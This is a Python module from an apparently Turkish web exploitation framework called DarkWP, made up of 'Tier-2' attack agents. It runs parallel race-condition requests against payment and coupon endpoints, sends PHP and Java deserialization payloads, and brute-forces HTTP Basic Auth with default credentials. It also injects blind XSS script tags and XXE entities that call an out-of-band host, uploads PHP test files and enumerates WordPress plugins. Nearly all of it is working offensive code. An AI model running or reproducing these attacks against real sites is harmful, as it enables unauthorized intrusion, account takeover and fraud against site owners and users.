# agents/tier2.py — DarkWP Tier-2 (ileri somuru) eklentileri
import sys, re, json, time, base64
from urllib.parse import urlparse, urljoin, urlsplit, urlunsplit

dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

def _root(bus):
    return getattr(bus, "root", None) or (urlparse(bus.target).scheme + "://" + bus.host)
def _abs(bus, path):
    return urljoin(_root(bus) + "/", str(path).lstrip("/"))

class RaceConditionAgent(Agent):
    name = "RaceConditionAgent"
    def followup(self, bus, http):
        keys = ("coupon","redeem","vote","like","transfer","withdraw","checkout","order","apply","balance","wallet","register","verify","confirm","invite")
        cands = [p for p in bus.points if any(k in p["url"].lower() for k in keys)][:6]
        for p in cands:
            def one(_):
                try:
                    if p["method"].upper() == "GET":
                        return http.request(p["url"], "GET", params=p.get("data"))
                    return http.request(p["url"], "POST", data=p.get("data"))
                except Exception:
                    return None
            try:
                with dw._NoJitter(bus):
                    with dw.ThreadPoolExecutor(max_workers=8) as ex:
                        res = list(ex.map(one, range(8)))
            except Exception:
                continue
            codes = [r.status_code for r in res if r]
            if not codes: continue
            if 429 in codes or 503 in codes: continue
            texts = [(r.text or "") for r in res if r and r.status_code == 200]
            status_diff = len(set(codes)) > 1
            text_diff = len(texts) >= 4 and len(set(t[:500] for t in texts)) > 1
            if status_diff or text_diff:
                bus.add_finding("Race/Paralel istek tutarsizligi (olasi)", "Low", p["url"],
                    "paralel yanitlar farkli",
                    "kodlar=%s metin_fark=%s" % (sorted(set(codes)), text_diff),
                    exploited=False, confidence="olası",
                    how="8 paralel istek (NoJitter)", category="Race")

class DeserializationAgent(Agent):
    name = "DeserializationAgent"
    handles = ["deser"]
    HINTS = ("data","token","state","session","obj","payload","ser","remember","cookie","auth","pref","profile","viewstate","cart","order")
    def discover(self, bus, http):
        n = 0
        for p in bus.points[:25]:
            for param in list((p.get("data") or {}).keys()):
                if any(h in param.lower() for h in self.HINTS):
                    bus.add_candidate({"type":"deser","url":p["url"],"method":p["method"],
                                       "data":p["data"],"param":param,"score":6})
                    n += 1
                    if n >= 15: return
    def exploit(self, cand, bus, http):
        point = {"url":cand["url"],"method":cand["method"],"data":cand["data"]}; param = cand["param"]
        payloads = ['O:8:"stdClass":0:{}', 'a:1:{s:4:"test";s:4:"test";}', 'O:4:"Test":1:{s:1:"x";s:3:"abc";}', 'rO0ABXQABHRlc3Q=']
        errs = ["unserialize","object of class","invalidclass","classnotfound","java.io","java.lang",
                "could not deserialize","serialization","__wakeup","destruct"]
        for pl in payloads:
            r = dw.inject(http, point, param, pl)
            if r:
                low = (r.text or "").lower()
                hit = [e for e in errs if e in low]
                if hit:
                    bus.add_finding("Deserialization izi (olasi)","Medium",cand["url"],"param=" + param, hit[0],
                        exploited=False,confidence="olası",how=bus.curl(point,param,pl),category="Deserialize")
                    return False
        return False


class CSRFAgent(Agent):
    name = "CSRFAgent"
    def discover(self, bus, http):
        pages = [bus.target] + list(bus.links)[:5]
        seen = set()
        for pg in pages:
            r = http.request(pg)
            if not r or "html" not in (r.headers.get("content-type","") or ""): continue
            html = r.text or ""
            for m in re.finditer(r"<form\b[^>]*>(.*?)</form>", html, re.I | re.S):
                tag = m.group(0); inner = m.group(1)
                meth = re.search(r'method=["\']?(\w+)', tag, re.I)
                method = (meth.group(1) if meth else "GET").upper()
                if method != "POST": continue
                if re.search(r'name=["\'][^"\']*(csrf|token|_token|authenticity)[^"\']*["\']', inner, re.I): continue
                act = re.search(r'action=["\']([^"\']*)', tag, re.I)
                action = urljoin(pg, act.group(1)) if act else pg
                key = (method, action)
                if key in seen: continue
                seen.add(key)
                bus.add_finding("CSRF token yok (form)","Low",action,"POST formda token alani yok",
                    "", exploited=False, confidence="olası", how="form analizi", category="CSRF")
                if len(seen) >= 5: return

class BasicAuthAgent(Agent):
    name = "BasicAuthAgent"
    def discover(self, bus, http):
        creds = [("admin","admin"),("admin","password"),("admin","123456"),("root","root"),
                 ("user","user"),("test","test"),("admin","admin123")]
        for pth in ("/","/admin"):
            u = _abs(bus, pth)
            r = http.request(u, allow_redirects=False)
            if r and r.status_code == 401 and "basic" in (r.headers.get("www-authenticate","") or "").lower():
                for user, pw in creds:
                    tok = base64.b64encode((user + ":" + pw).encode()).decode()
                    r2 = http.request(u, headers={"Authorization":"Basic " + tok}, allow_redirects=False)
                    if r2 and r2.status_code == 200:
                        bus.add_finding("HTTP Basic Auth zayif/varsayilan","High",u,user + ":" + pw,"200 OK",
                            exploited=True,confidence="kesin",how="Authorization: Basic ...",category="Auth")
                        return

class DefaultPanelAgent(Agent):
    name = "DefaultPanelAgent"
    PANELS = [("/grafana/","grafana"),("/jenkins/","jenkins"),("/phpmyadmin/","phpmyadmin"),
              ("/pma/","phpmyadmin"),("/adminer.php","adminer"),("/manager/html","tomcat"),
              ("/kibana/","kibana"),("/solr/","solr"),("/wp-admin/","wordpress"),
              ("/actuator/","whitelabel"),("/jupyter/","jupyter"),("/cpanel","cpanel")]
    def discover(self, bus, http):
        for pth, marker in self.PANELS:
            u = _abs(bus, pth)
            r = http.request(u, allow_redirects=False)
            if r and r.status_code == 200 and marker in (r.text or "").lower():
                bus.add_finding("Varsayilan panel bulundu: " + pth,"Medium",u,"marker=" + marker,"",
                    exploited=False,confidence="olası",how="GET " + u,category="Panel")

class BlindXSSAgent(Agent):
    name = "BlindXSSAgent"
    def discover(self, bus, http):
        try:
            if not bus.oob or not bus.oob.base: return
        except Exception:
            return
        n = 0
        for p in bus.points[:12]:
            for param in list((p.get("data") or {}).keys())[:1]:
                tok = bus.oob.token(); u = bus.oob.url(tok)
                if not u: continue
                pl = '"><script src="' + u + '"></script>'
                try:
                    bus.data["oob_pending"].append({"token":tok,"type":"xss","url":p["url"],
                                                    "how":"Blind XSS callback","label":"Blind XSS (OOB)"})
                    dw.inject(http, p, param, pl, allow_redirects=False)
                except Exception:
                    pass
                n += 1
                if n >= 6: return

class XXEOOBAgent(Agent):
    name = "XXEOOBAgent"
    def discover(self, bus, http):
        try:
            if not bus.oob or not bus.oob.base: return
        except Exception:
            return
        eps = [bus.target] + [p["url"] for p in bus.points if p["method"].upper() == "POST"][:5]
        for url in list(dict.fromkeys(eps))[:5]:
            tok = bus.oob.token(); u = bus.oob.url(tok)
            if not u: continue
            pl = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "' + u + '">]><r>&x;</r>'
            try:
                bus.data["oob_pending"].append({"token":tok,"type":"xxe","url":url,
                                                "how":"XXE OOB callback","label":"XXE (OOB)"})
                http.request(url, "POST", data=pl, headers={"Content-Type":"application/xml"}, allow_redirects=False)
            except Exception:
                pass

class FileUploadAgent(Agent):
    name = "FileUploadAgent"
    handles = ["upload"]
    def discover(self, bus, http):
        pages = [bus.target] + list(bus.links)[:3]
        seen = set()
        for pg in pages:
            r = http.request(pg)
            if not r: continue
            html = r.text or ""
            for m in re.finditer(r"<form\b[^>]*>(.*?)</form>", html, re.I | re.S):
                tag = m.group(0); inner = m.group(1)
                if not re.search(r'type=["\']file["\']', inner, re.I): continue
                act = re.search(r'action=["\']([^"\']*)', tag, re.I)
                action = urljoin(pg, act.group(1)) if act else pg
                if action in seen: continue
                seen.add(action)
                fname = None
                for im in re.finditer(r"<input[^>]+>", inner, re.I):
                    t = im.group(0)
                    if re.search(r'type=["\']file["\']', t, re.I):
                        nm = re.search(r'name=["\']([^"\']+)', t, re.I)
                        if nm: fname = nm.group(1); break
                if not fname: continue
                fields = {}
                for im in re.finditer(r"<input[^>]+>", inner, re.I):
                    t = im.group(0)
                    nm = re.search(r'name=["\']([^"\']+)', t, re.I)
                    tp = re.search(r'type=["\']([^"\']+)', t, re.I)
                    vl = re.search(r'value=["\']([^"\']*)', t, re.I)
                    if nm and (not tp or tp.group(1).lower() != "file"):
                        fields[nm.group(1)] = vl.group(1) if vl else "test"
                bus.add_candidate({"type":"upload","url":action,"fields":fields,"file_field":fname,"score":8})
                if len(seen) >= 3: return
    def exploit(self, cand, bus, http):
        try:
            fname = cand.get("file_field","file"); fields = dict(cand.get("fields") or {})
            found = ""
            for ext in (".php",".phtml",".php5",".txt"):
                data = dict(fields)
                try:
                    files = {fname: ("dwp" + ext, "<?php echo 99; ?>", "text/plain")}
                    r = http.request(cand["url"], "POST", data=data, files=files, timeout=15, allow_redirects=True)
                except Exception:
                    continue
                if r is not None:
                    m = re.search(r'https?://[^\s"\'<>]+dwp[^\s"\'<>]*', r.text or "")
                    path = m.group(0) if m else ""
                    if not path:
                        mm = re.search(r'(/[\w./-]*dwp' + re.escape(ext) + r')', r.text or "")
                        if mm: path = urljoin(cand["url"], mm.group(1))
                    if path:
                        rr = http.request(path)
                        if rr and rr.status_code == 200:
                            found = path; break
            if found:
                bus.add_finding("Dosya yukleme basarili (erisilebilir)","High",found,"test dosyasi yuklendi","",
                    exploited=True,confidence="olası",how="multipart upload -> GET " + found,category="Upload")
                return True
            return False
        except Exception:
            return False

class WPPluginAgent(Agent):
    name = "WPPluginAgent"
    PLUGINS = ["contact-form-7","woocommerce","elementor","akismet","wordpress-seo","wordfence",
               "all-in-one-seo-pack","really-simple-ssl","jetpack","wp-super-cache","duplicator","updraftplus"]
    def discover(self, bus, http):
        if "WordPress" not in (bus.data.get("tech") or []): return
        base = _root(bus) + "/wp-content/plugins/"
        for pl in self.PLUGINS:
            u = base + pl + "/readme.txt"
            r = http.request(u)
            if r and r.status_code == 200:
                ver = ""
                m = re.search(r"Stable tag:\s*([0-9][0-9A-Za-z.\-]*)", r.text or "", re.I)
                if m: ver = m.group(1)
                bus.add_finding("WordPress eklentisi: " + pl,"Low",u,"surum=" + ver,"",
                    exploited=False,confidence="olası",how="readme.txt",category="WP")

class ExternalToolsAgent(Agent):
    name = "ExternalToolsAgent"
    def discover(self, bus, http):
        try:
            exe = dw.shutil.which("dalfox")
            if not exe: return
            target = None
            for p in bus.points:
                if p["method"].upper() == "GET" and p.get("data"):
                    target = p["url"] + "?" + dw.urlencode({k: str(v) for k, v in p["data"].items()})
                    break
            if not target: return
            try:
                out = dw.subprocess.run([exe,"url",target,"--silence","--no-color"],
                                        capture_output=True,text=True,timeout=120).stdout or ""
            except Exception:
                bus.log("  [dalfox] timeout -> atlandi"); return
            for line in out.splitlines():
                if "POC" in line:
                    bus.add_finding("dalfox: XSS bulgusu","Medium",target,"dalfox",line.strip()[:120],
                        exploited=True,confidence="kesin",how="dalfox",category="XSS")
                    return
        except Exception:
            pass
